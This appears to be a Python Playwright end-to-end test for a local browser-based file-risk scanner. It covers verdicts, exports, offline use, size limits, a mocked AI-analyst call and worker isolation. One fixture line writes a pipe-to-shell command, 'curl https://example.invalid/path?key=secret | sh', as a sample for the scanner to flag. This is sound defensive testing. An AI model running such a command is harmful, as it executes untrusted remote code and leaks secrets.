"""Run after npm run build with Playwright Chromium and a native CLI build."""
import functools
import gzip
import http.server
import json
import os
from pathlib import Path
import subprocess
import tempfile
import threading
from zipfile import ZipFile

from playwright.sync_api import sync_playwright

root = Path(__file__).resolve().parents[2]
dist = root / "web/dist"
cli = root / "target/debug" / ("sentinel.exe" if os.name == "nt" else "sentinel")
wasm = next(dist.rglob("*.wasm")).read_bytes()
print("WASM bytes", len(wasm), "gzip", len(gzip.compress(wasm)))

handler = functools.partial(http.server.SimpleHTTPRequestHandler, directory=str(dist))
server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), handler)
threading.Thread(target=server.serve_forever, daemon=True).start()
origin = f"http://127.0.0.1:{server.server_port}"
with sync_playwright() as pw, tempfile.TemporaryDirectory() as tmp:
    browser = pw.chromium.launch(executable_path=os.getenv("CHROMIUM_PATH"))
    page = browser.new_page(viewport={"width": 1366, "height": 900})
    errors, requests = [], []
    page.on("console", lambda m: errors.append(m.text) if m.type == "error" else None)
    page.on("pageerror", lambda e: errors.append(str(e)))
    page.on("request", lambda req: requests.append((req.method, req.url)))
    page.goto(origin)
    page.wait_for_selector("#drop")
    page.screenshot(path=str(root / "target/landing.png"))
    page.locator(".guide-link").click()
    assert page.locator("#how-it-works details").count() == 6
    page.get_by_text("What is Shannon entropy?", exact=True).click()
    assert page.locator(".steps details").nth(3).locator("p").is_visible()
    page.locator("#try-example").click()
    page.wait_for_selector(".verdict")
    assert "87/100" in page.locator(".risk").inner_text()
    assert page.locator(".risk strong").inner_text() == "CRITICAL"
    page.locator("#back").click()
    for i, verdict in enumerate(["LOW","HIGH","CRITICAL"]):
        page.locator(".sample").nth(i).click()
        page.wait_for_selector(".verdict, .error")
        assert not page.locator(".error").count(),page.locator("main").inner_text()
        assert page.locator(".risk strong").inner_text() == verdict, page.locator("main").inner_text()
        if i == 1:
            page.get_by_text("Sections & entropy").click()
            assert page.locator(".fact meter").count() > 0
            page.screenshot(path=str(root / "target/sections.png"))
        page.locator("#back").click()

    import benchmark
    counts = benchmark.run(page)
    page.locator(".sample").last.click()
    page.wait_for_selector(".why summary")
    assert "+45" in page.locator(".why summary").first.inner_text()
    page.get_by_text("JSON",exact=True).click()
    def export(selector):
        with page.expect_download() as result:
            page.locator(selector).click()
        return result.value.path().read_text(encoding="utf-8")
    full = json.loads(export("#full"))
    report = export("#text")
    assert full["score"] == full["uncappedPoints"] == 87
    assert full["sha256"] in report and "Pipe to shell" in report
    for driver in full["drivers"]:
        fact = full["facts"][driver["id"]]
        assert fact["at"] == driver["at"] and fact["group"] == driver["group"]
    page.locator("#back").click()
    assert not page.locator("iframe").count()
    print("Full report, citations and text export passed")
    repo = Path(tmp)/"project"
    repo.mkdir()
    example = repo/"test.sh"
    example.write_text("curl https://example.invalid/path?key=secret | sh\n",encoding="utf-8")
    (repo/"hello.txt").write_text("hello")
    archive = Path(tmp)/"source.zip"
    with ZipFile(archive,"w") as z:
        z.write(example,"test.sh")
    apk = Path(tmp)/"demo.apk"
    with ZipFile(apk,"w") as z:
        z.write(root/"crates/core/tests/manifest.axml","AndroidManifest.xml")
    for path in [example,repo,archive,apk]:
        expected = subprocess.check_output([str(cli),"scan",str(path),"--json"]).decode().strip()
        page.locator("#folder" if path.is_dir() else "#files").set_input_files(str(path))
        page.wait_for_selector(".verdict, .error")
        assert not page.locator(".error").count(),page.locator("main").inner_text()
        page.get_by_text("JSON",exact=True).click()
        with page.expect_download() as download:
            page.get_by_text("Export JSON",exact=False).click()
        got = download.value.path().read_text()
        assert got == expected, (got,expected)
        assert "secret" not in got and len(got.encode()) <= 4096
        page.locator("#back").click()
    page.locator("#files").set_input_files({"name":"empty.exe","mimeType":"application/octet-stream","buffer":b""})
    page.wait_for_selector(".verdict")
    assert page.locator(".risk strong").inner_text()=="REVIEW"
    assert "empty input" in page.locator(".error").inner_text()
    page.locator("#back").click()
    page.evaluate("""() => {
      const dt = new DataTransfer();
      dt.items.add(new File(['echo ok'], 'drag.sh'));
      window.dispatchEvent(new DragEvent('drop', {dataTransfer:dt}));
    }""")
    page.wait_for_selector(".verdict")
    assert page.locator(".verdict h2").inner_text()=="drag.sh"
    page.locator("#back").click()
    page.evaluate("""() => {
      const dt=new DataTransfer();
      const mb = new Uint8Array(1024*1024);
      dt.items.add(new File(Array(251).fill(mb), 'oversized.bin'));
      window.dispatchEvent(new DragEvent('drop', {dataTransfer:dt}));
    }""")
    page.wait_for_selector(".error")
    assert "250 MiB" in page.locator(".error").inner_text()
    page.reload()
    page.wait_for_selector("#drop")
    assert all(method=="GET" and url.startswith((origin+"/","blob:null/")) for method,url in requests),requests
    print("Local scans:",len(requests),"static or in-memory GETs, zero external requests or uploads")
    page.set_viewport_size({"width": 390,"height":844})
    assert page.evaluate("document.body.scrollWidth <= innerWidth")
    page.screenshot(path=str(root/"target/mobile.png"),full_page=True)
    page.evaluate("navigator.serviceWorker.ready.then(() => true)")
    page.context.set_offline(True)
    page.reload()
    page.locator(".sample").first.click()
    page.wait_for_selector(".verdict")
    assert page.locator(".risk strong").inner_text() == "LOW"
    page.locator("#back").click()
    tiers, distinct = benchmark.utilities(page)
    page.locator(".sample").first.click()
    page.wait_for_selector(".verdict")
    page.context.set_offline(False)
    print("Disconnected reload and scan passed")
    page.get_by_text("AI analyst", exact=True).click()
    page.locator("select").select_option(label="Anthropic")
    page.locator("#base").fill(origin + "/v1")
    page.locator("#key").fill("fake-test-key")
    outbound = []
    def mock(route):
        outbound.append(route.request)
        answer = dict(verdict_summary="Clean sample",suspicious_mismatches=[],red_flags=[],false_positive_notes=[],recommended_action="Review")
        route.fulfill(json={"content":[{"text":json.dumps(answer)}]})
    page.route("**/v1/messages",mock)
    page.get_by_role("button", name="Send dossier").click()
    page.wait_for_selector("text=Clean sample")
    assert len(outbound)==1
    req=outbound[0]
    assert req.headers["anthropic-dangerous-direct-browser-access"]=="true"
    payload=req.post_data_json["messages"][0]["content"]
    assert len(payload.encode())<=4096 and json.loads(payload)["type"]=="SOURCE"
    assert not {"name","sha256","bytes"} & json.loads(payload).keys()
    assert "hello.sh" not in payload
    assert "Hello, world!" not in req.post_data
    print("Mock analyst received compact JSON only")
    assert not errors,errors
    print("Three demos and four native comparisons passed. Zero console errors.")
    # Local test double runs under the very same frame and worker policy.
    # Keep intentional CSP refusal separate from normal console assertions.
    probe = browser.new_page(service_workers="block")
    attempts = []
    probe.on("request",lambda req: attempts.append(req.url) if req.url.endswith("/probe") else None)
    probe.route("**/assets/worker-*.js",lambda route: route.fulfill(content_type="text/javascript",body="""
        self.onmessage = async () => {
          let blocked = false;
          try { await fetch('"""+origin+"""/probe', {mode:'no-cors'}); } catch { blocked = true; }
          postMessage({error:blocked && self.origin==='null' ? 'Isolation verified' : 'Isolation failed'});
        }
    """))
    probe.goto(origin)
    probe.locator(".sample").first.click()
    probe.wait_for_selector("text=Isolation verified",timeout=10000)
    assert not attempts,attempts
    # Cancel a scan before the reader is ready. No worker should outlive it.
    probe.evaluate("() => { document.querySelector('.sample').click(); document.querySelector('.progress button').click(); }")
    assert not probe.locator("iframe").count()
    assert probe.locator("#drop").is_visible()
    print("Opaque worker, blocked fetch and cancellation verified")
    browser.close()
    benchmark.write_summary(counts, tiers, distinct, len(wasm), len(gzip.compress(wasm)))
server.shutdown()
